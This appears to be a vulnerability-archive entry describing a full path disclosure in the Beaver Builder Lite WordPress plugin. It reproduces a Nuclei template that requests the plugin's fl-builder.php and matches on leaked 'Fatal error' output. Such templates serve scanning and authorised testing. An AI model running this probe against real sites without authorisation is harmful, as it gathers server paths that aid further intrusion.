---
title: 'wp-beaver-builder-lite-version-fpd: Beaver Builder Page Builder - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Beaver Builder Page Builder
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-beaver-builder-lite-version-fpd.yaml
biupoc_url: https://poc.biu.life/ti/Qus1U7fNtfPup5LnCbDpoz133SwKY44XZeF6v4PP0rUmf-RiL7d1gyUwMvzbmDyLYB52Jou00r0MnED7xw6aDRhWN1qalVS3qw4I_OUzDPMnCvnbP8a1J810lVk
references:
- https://pentest-tools.com/vulnerabilities-exploits/beaver-builder-page-builder-full-path-disclosure_28391
- https://s4e.io/tools/beaver-builder-page-builder-full-path-disclosure-scanner
- https://www.wordfence.com/blog/2026/01/wordfence-intelligence-weekly-wordpress-vulnerability-report-december-15-2025-to-january-4-2026/
- https://cve.imfht.com/poc_detail/eb79afc1b50ab81b361290d4d1c372c67123c196
---

# wp-beaver-builder-lite-version-fpd: Beaver Builder Page Builder - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Qus1U7fNtfPup5LnCbDpoz133SwKY44XZeF6v4PP0rUmf-RiL7d1gyUwMvzbmDyLYB52Jou00r0MnED7xw6aDRhWN1qalVS3qw4I_OUzDPMnCvnbP8a1J810lVk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Beaver Builder Page Builder
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Beaver Builder Page Builder WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-beaver-builder-lite-version-fpd

info:
  name: Beaver Builder Page Builder - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    Beaver Builder Page Builder WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain sever file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/beaver-builder-lite-version/
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/beaver-builder-lite-version/"
  tags: debug,wordpress,wp,wp-plugin,beaver-builder-lite-version,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/beaver-builder-lite-version/fl-builder.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "Uncaught Error", "beaver-builder-lite-version")'
        condition: and
# digest: 490a00463044022024b456bcc91be0ec41683252beb6e8ec66ca533ca6bfd4a8e43f91b3fdd0a83102205c23165a1fc2ed8d92cb8f5b2716f776e2942dd85fc9c719797027c99ce2bf41:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-beaver-builder-lite-version-fpd-beaver-builder-page-builder-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-beaver-builder-lite-version-fpd-beaver-builder-page-builder-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-beaver-builder-lite-version-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/beaver-builder-page-builder-full-path-disclosure_28391
- https://s4e.io/tools/beaver-builder-page-builder-full-path-disclosure-scanner
- https://www.wordfence.com/blog/2026/01/wordfence-intelligence-weekly-wordpress-vulnerability-report-december-15-2025-to-january-4-2026/
- https://cve.imfht.com/poc_detail/eb79afc1b50ab81b361290d4d1c372c67123c196
